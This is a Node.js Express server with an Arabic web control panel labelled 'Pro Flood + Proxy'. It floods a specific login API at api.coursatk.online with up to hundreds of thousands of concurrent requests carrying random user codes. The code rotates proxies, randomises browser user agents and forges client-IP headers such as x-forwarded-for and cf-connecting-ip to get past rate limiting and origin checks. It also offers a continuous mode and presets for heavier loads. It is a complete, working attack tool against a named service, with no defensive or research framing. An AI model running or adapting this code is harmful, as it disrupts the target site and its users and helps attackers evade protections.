const express = require('express');
const axios = require('axios');
const { v4: uuidv4 } = require('uuid');
const { HttpsProxyAgent } = require('https-proxy-agent');
const { HttpProxyAgent } = require('http-proxy-agent');
const http = require('http');
const https = require('https');

const app = express();
app.use(express.json({ limit: '2mb' }));

const PORT = process.env.PORT || 3000;

// Agents عادية (من غير بروكسي)
const httpAgent = new http.Agent({ keepAlive: true, maxSockets: 150 });
const httpsAgent = new https.Agent({ keepAlive: true, maxSockets: 150 });

let isRunning = false;
let totalSent = 0;
let totalSuccess = 0;
let totalFail = 0;
let startTime = null;
let logs = [];
let proxyList = [];
let proxyIndex = 0;

let currentConfig = {
  totalRequests: 25000,
  concurrency: 55,
  delayMs: 25,
  continuous: false,
  spoofGeo: true,
  useProxy: false
};

// دول للتدوير
const countries = [
  { code: 'EG', lang: 'ar-EG,ar;q=0.9,en;q=0.8', ip: '156.208.' },
  { code: 'SA', lang: 'ar-SA,ar;q=0.9,en;q=0.8', ip: '188.236.' },
  { code: 'AE', lang: 'ar-AE,ar;q=0.9,en;q=0.8', ip: '5.195.' },
  { code: 'US', lang: 'en-US,en;q=0.9', ip: '104.28.' },
  { code: 'DE', lang: 'de-DE,de;q=0.9,en;q=0.8', ip: '178.63.' },
  { code: 'FR', lang: 'fr-FR,fr;q=0.9,en;q=0.8', ip: '51.15.' },
  { code: 'TR', lang: 'tr-TR,tr;q=0.9,en;q=0.8', ip: '78.186.' },
  { code: 'IN', lang: 'en-IN,en;q=0.9', ip: '49.36.' },
  { code: 'BR', lang: 'pt-BR,pt;q=0.9,en;q=0.8', ip: '187.19.' },
  { code: 'RU', lang: 'ru-RU,ru;q=0.9,en;q=0.8', ip: '95.173.' },
  { code: 'GB', lang: 'en-GB,en;q=0.9', ip: '51.89.' },
  { code: 'NL', lang: 'nl-NL,nl;q=0.9,en;q=0.8', ip: '45.87.' }
];

const userAgents = [
  'Mozilla/5.0 (iPhone; CPU iPhone OS 17_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/131.0.6778.154 Mobile/15E148 Safari/604.1',
  'Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.6778.135 Mobile Safari/537.36',
  'Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.102 Mobile Safari/537.36',
  'Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Mobile/15E148 Safari/604.1',
  'Mozilla/5.0 (Linux; Android 14; SM-A546B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.6778.104 Mobile Safari/537.36'
];

function randomUserCode() {
  return Math.floor(100000000 + Math.random() * 900000000).toString();
}

function randomUUID() {
  return uuidv4().replace(/-/g, '');
}

function randomIP(prefix) {
  return prefix + Math.floor(Math.random() * 255) + '.' + Math.floor(Math.random() * 255);
}

function parseProxy(line) {
  line = line.trim();
  if (!line) return null;

  // user:pass@ip:port
  if (line.includes('@')) {
    const [auth, hostPort] = line.split('@');
    const [user, pass] = auth.split(':');
    const [host, port] = hostPort.replace(/^https?:\/\//, '').split(':');
    return { host, port: parseInt(port), auth: { username: user, password: pass } };
  }

  // ip:port أو http://ip:port
  line = line.replace(/^https?:\/\//, '');
  const [host, port] = line.split(':');
  if (!host || !port) return null;
  return { host, port: parseInt(port) };
}

function getNextProxy() {
  if (!proxyList.length || !currentConfig.useProxy) return null;
  const proxy = proxyList[proxyIndex % proxyList.length];
  proxyIndex++;
  return proxy;
}

function createAgent(proxy) {
  if (!proxy) return null;
  const proxyUrl = proxy.auth
    ? `http://${proxy.auth.username}:${proxy.auth.password}@${proxy.host}:${proxy.port}`
    : `http://${proxy.host}:${proxy.port}`;

  return {
    httpAgent: new HttpProxyAgent(proxyUrl),
    httpsAgent: new HttpsProxyAgent(proxyUrl)
  };
}

function getRandomHeaders() {
  const country = countries[Math.floor(Math.random() * countries.length)];
  const ua = userAgents[Math.floor(Math.random() * userAgents.length)];
  const fakeIP = randomIP(country.ip);

  const headers = {
    'user-agent': ua,
    'accept': 'application/json',
    'content-type': 'application/json',
    'origin': 'https://coursatk.online',
    'referer': 'https://coursatk.online/',
    'accept-encoding': 'gzip, deflate, br, zstd',
    'accept-language': country.lang,
    'sec-fetch-site': 'same-site',
    'sec-fetch-mode': 'cors',
    'sec-fetch-dest': 'empty',
    'sec-ch-ua-mobile': '?1',
    'priority': 'u=1, i',
    'sec-ch-ua-platform': Math.random() > 0.45 ? '"Android"' : '"iOS"',
    'sec-ch-ua': '"Android WebView";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
    'x-requested-with': 'com.mycompany.app.soulbrowser'
  };

  if (currentConfig.spoofGeo) {
    headers['x-forwarded-for'] = fakeIP;
    headers['x-real-ip'] = fakeIP;
    headers['cf-connecting-ip'] = fakeIP;
    headers['true-client-ip'] = fakeIP;
    headers['x-client-ip'] = fakeIP;
  }

  return { headers, country: country.code, fakeIP };
}

async function sendOne() {
  const user_code = randomUserCode();
  const uuid = randomUUID();
  const { headers, country, fakeIP } = getRandomHeaders();
  const proxy = getNextProxy();
  const agents = createAgent(proxy);

  const axiosConfig = {
    headers,
    timeout: 13000,
    validateStatus: () => true,
    maxRedirects: 0
  };

  if (agents) {
    axiosConfig.httpAgent = agents.httpAgent;
    axiosConfig.httpsAgent = agents.httpsAgent;
  } else {
    axiosConfig.httpAgent = httpAgent;
    axiosConfig.httpsAgent = httpsAgent;
  }

  try {
    const res = await axios.post(
      'https://api.coursatk.online/api/v1/user/login',
      { user_code, uuid },
      axiosConfig
    );

    totalSent++;
    const ok = res.status >= 200 && res.status < 500;
    if (ok) totalSuccess++;
    else totalFail++;

    logs.unshift({
      time: new Date().toLocaleTimeString('ar-EG'),
      status: res.status,
      country,
      ip: fakeIP,
      proxy: proxy ? `${proxy.host}:${proxy.port}` : 'Direct',
      code: user_code.slice(0, 3) + '***'
    });
    if (logs.length > 50) logs.pop();

  } catch (err) {
    totalSent++;
    totalFail++;
    logs.unshift({
      time: new Date().toLocaleTimeString('ar-EG'),
      status: 'ERR',
      country: '-',
      ip: '-',
      proxy: proxy ? `${proxy.host}:${proxy.port}` : 'Direct',
      code: '---'
    });
    if (logs.length > 50) logs.pop();
  }
}

async function runAttack() {
  isRunning = true;
  totalSent = 0;
  totalSuccess = 0;
  totalFail = 0;
  logs = [];
  startTime = Date.now();
  proxyIndex = 0;

  do {
    let completed = 0;
    const target = currentConfig.continuous ? Infinity : currentConfig.totalRequests;

    while (isRunning && completed < target) {
      const batchSize = Math.min(
        currentConfig.concurrency,
        currentConfig.continuous ? currentConfig.concurrency : target - completed
      );

      const promises = [];
      for (let i = 0; i < batchSize; i++) {
        promises.push(sendOne());
      }
      await Promise.all(promises);
      completed += batchSize;

      if (currentConfig.delayMs > 0 && isRunning) {
        await new Promise(r => setTimeout(r, currentConfig.delayMs));
      }
    }
  } while (isRunning && currentConfig.continuous);

  isRunning = false;
}

// ========== API ==========
app.get('/api/status', (req, res) => {
  const elapsed = startTime ? (Date.now() - startTime) / 1000 : 0;
  const rps = elapsed > 0 ? (totalSent / elapsed).toFixed(1) : 0;
  const successRate = totalSent > 0 ? ((totalSuccess / totalSent) * 100).toFixed(1) : 0;

  res.json({
    isRunning,
    totalSent,
    totalSuccess,
    totalFail,
    elapsed: elapsed.toFixed(1),
    rps,
    successRate,
    config: currentConfig,
    proxyCount: proxyList.length,
    logs: logs.slice(0, 30)
  });
});

app.post('/api/start', (req, res) => {
  if (isRunning) return res.status(400).json({ error: 'Already running' });

  const b = req.body || {};

  // معالجة البروكسيات
  if (b.proxies && typeof b.proxies === 'string') {
    proxyList = b.proxies
      .split('\n')
      .map(l => parseProxy(l))
      .filter(Boolean);
  }

  currentConfig = {
    totalRequests: Math.min(parseInt(b.totalRequests) || 25000, 300000),
    concurrency: Math.min(Math.max(parseInt(b.concurrency) || 55, 1), 120),
    delayMs: Math.max(parseInt(b.delayMs) || 25, 0),
    continuous: !!b.continuous,
    spoofGeo: b.spoofGeo !== false,
    useProxy: !!b.useProxy && proxyList.length > 0
  };

  runAttack();
  res.json({ ok: true, config: currentConfig, proxiesLoaded: proxyList.length });
});

app.post('/api/stop', (req, res) => {
  isRunning = false;
  res.json({ ok: true });
});

app.get('/', (req, res) => {
  res.send(`<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Pro Flood + Proxy</title>
<style>
  :root{--bg:#0b1120;--card:#1e293b;--accent:#38bdf8;--green:#22c55e;--red:#ef4444;--text:#e2e8f0;--muted:#94a3b8}
  *{box-sizing:border-box;margin:0;padding:0}
  body{font-family:system-ui,sans-serif;background:var(--bg);color:var(--text);padding:18px;min-height:100vh}
  .container{max-width:980px;margin:0 auto}
  h1{text-align:center;color:var(--accent);margin-bottom:6px;font-size:1.55rem}
  .sub{text-align:center;color:var(--muted);margin-bottom:20px;font-size:.88rem}
  .grid{display:grid;grid-template-columns:1fr 1fr;gap:14px}
  @media(max-width:800px){.grid{grid-template-columns:1fr}}
  .card{background:var(--card);border-radius:14px;padding:18px}
  label{display:block;color:var(--muted);font-size:.8rem;margin-bottom:4px}
  input,textarea,select{width:100%;padding:10px;border-radius:8px;border:1px solid #334155;background:#0f172a;color:#fff;font-size:14px;margin-bottom:11px}
  textarea{min-height:90px;resize:vertical;font-family:monospace;font-size:12px}
  .row{display:flex;gap:10px}
  .row>div{flex:1}
  .btns{display:flex;gap:8px;margin-top:4px}
  button{flex:1;padding:12px;border:none;border-radius:8px;font-weight:700;font-size:13px;cursor:pointer}
  .start{background:var(--green);color:#fff}
  .stop{background:var(--red);color:#fff}
  .preset{background:#334155;color:#fff;font-size:12px;padding:8px}
  .status{text-align:center;font-size:1.15rem;font-weight:700;margin:10px 0}
  .on{color:var(--green)}.off{color:var(--red)}
  .stats{display:grid;grid-template-columns:repeat(4,1fr);gap:8px;margin-top:10px}
  .stat{background:#0f172a;padding:10px 4px;border-radius:9px;text-align:center}
  .stat b{display:block;font-size:1.15rem;color:var(--accent)}
  .stat span{font-size:.7rem;color:var(--muted)}
  .logs{max-height:260px;overflow-y:auto;font-size:.78rem;margin-top:10px}
  .log-item{display:grid;grid-template-columns:60px 50px 40px 1fr 70px;gap:6px;padding:5px 6px;border-bottom:1px solid #334155;color:var(--muted);align-items:center}
  .badge{padding:2px 6px;border-radius:5px;font-size:.68rem;font-weight:600;text-align:center}
  .ok{background:#14532d;color:#86efac}.err{background:#7f1d1d;color:#fca5a5}
  .switches{display:flex;gap:14px;margin:8px 0;flex-wrap:wrap;font-size:.82rem;color:var(--muted)}
</style>
</head>
<body>
<div class="container">
  <h1>Pro Flood + Proxy Control</h1>
  <p class="sub">تدوير بروكسيات + Geo Spoof + إحصائيات حية</p>

  <div class="grid">
    <div class="card">
      <label>إجمالي الطلبات</label>
      <input type="number" id="total" value="30000">

      <div class="row">
        <div><label>Concurrency</label><input type="number" id="conc" value="60" min="1" max="120"></div>
        <div><label>Delay (ms)</label><input type="number" id="delay" value="20" min="0"></div>
      </div>

      <div class="switches">
        <label><input type="checkbox" id="continuous"> Continuous</label>
        <label><input type="checkbox" id="spoof" checked> Geo Spoof</label>
        <label><input type="checkbox" id="useProxy"> استخدام البروكسيات</label>
      </div>

      <label>قائمة البروكسيات (سطر لكل واحد)</label>
      <textarea id="proxies" placeholder="ip:port&#10;user:pass@ip:port&#10;http://ip:port"></textarea>

      <div class="btns">
        <button class="start" onclick="start()">تشغيل قوي</button>
        <button class="stop" onclick="stop()">إيقاف</button>
      </div>

      <div style="margin-top:12px;display:flex;gap:6px;flex-wrap:wrap">
        <button class="preset" onclick="setPreset(8000,35,50)">خفيف</button>
        <button class="preset" onclick="setPreset(25000,55,25)">متوسط</button>
        <button class="preset" onclick="setPreset(60000,75,15)">ثقيل</button>
        <button class="preset" onclick="setPreset(0,65,20);document.getElementById('continuous').checked=true">مستمر</button>
      </div>
    </div>

    <div class="card">
      <div class="status off" id="st">متوقف</div>
      <div class="stats">
        <div class="stat"><b id="sent">0</b><span>مرسل</span></div>
        <div class="stat"><b id="ok">0</b><span>نجاح</span></div>
        <div class="stat"><b id="fail">0</b><span>فشل</span></div>
        <div class="stat"><b id="rps">0</b><span>RPS</span></div>
      </div>
      <div class="stats" style="margin-top:8px">
        <div class="stat"><b id="rate">0%</b><span>نجاح</span></div>
        <div class="stat"><b id="time">0s</b><span>وقت</span></div>
        <div class="stat"><b id="proxiesCount">0</b><span>بروكسي</span></div>
        <div class="stat"><b id="mode">-</b><span>وضع</span></div>
      </div>
    </div>
  </div>

  <div class="card" style="margin-top:14px">
    <div style="display:flex;justify-content:space-between;margin-bottom:6px">
      <strong>آخر العمليات</strong>
      <small style="color:var(--muted)">Time | Status | Country | Proxy | Code</small>
    </div>
    <div class="logs" id="logs"></div>
  </div>
</div>

<script>
  function setPreset(t,c,d){
    document.getElementById('total').value = t || 30000;
    document.getElementById('conc').value = c;
    document.getElementById('delay').value = d;
  }

  async function refresh(){
    try{
      const r = await fetch('/api/status');
      const d = await r.json();
      document.getElementById('st').textContent = d.isRunning ? 'شغال الآن' : 'متوقف';
      document.getElementById('st').className = 'status '+(d.isRunning?'on':'off');
      document.getElementById('sent').textContent = d.totalSent.toLocaleString();
      document.getElementById('ok').textContent = d.totalSuccess.toLocaleString();
      document.getElementById('fail').textContent = d.totalFail.toLocaleString();
      document.getElementById('rps').textContent = d.rps;
      document.getElementById('rate').textContent = d.successRate+'%';
      document.getElementById('time').textContent = d.elapsed+'s';
      document.getElementById('proxiesCount').textContent = d.proxyCount;
      document.getElementById('mode').textContent = d.config.continuous ? 'Continuous' : 'Finite';

      document.getElementById('logs').innerHTML = d.logs.map(l=>\`
        <div class="log-item">
          <span>\${l.time}</span>
          <span class="badge \${l.status==='ERR'||l.status>=500?'err':'ok'}">\${l.status}</span>
          <span>\${l.country}</span>
          <span style="font-size:.72rem;overflow:hidden;text-overflow:ellipsis">\${l.proxy}</span>
          <span>\${l.code}</span>
        </div>\`).join('');
    }catch(e){}
  }

  async function start(){
    await fetch('/api/start',{
      method:'POST',
      headers:{'Content-Type':'application/json'},
      body:JSON.stringify({
        totalRequests: document.getElementById('total').value,
        concurrency: document.getElementById('conc').value,
        delayMs: document.getElementById('delay').value,
        continuous: document.getElementById('continuous').checked,
        spoofGeo: document.getElementById('spoof').checked,
        useProxy: document.getElementById('useProxy').checked,
        proxies: document.getElementById('proxies').value
      })
    });
    refresh();
  }

  async function stop(){
    await fetch('/api/stop',{method:'POST'});
    refresh();
  }

  setInterval(refresh,900);
  refresh();
</script>
</body>
</html>`);
});

app.listen(PORT, () => console.log('Pro Flood + Proxy ready on port', PORT));
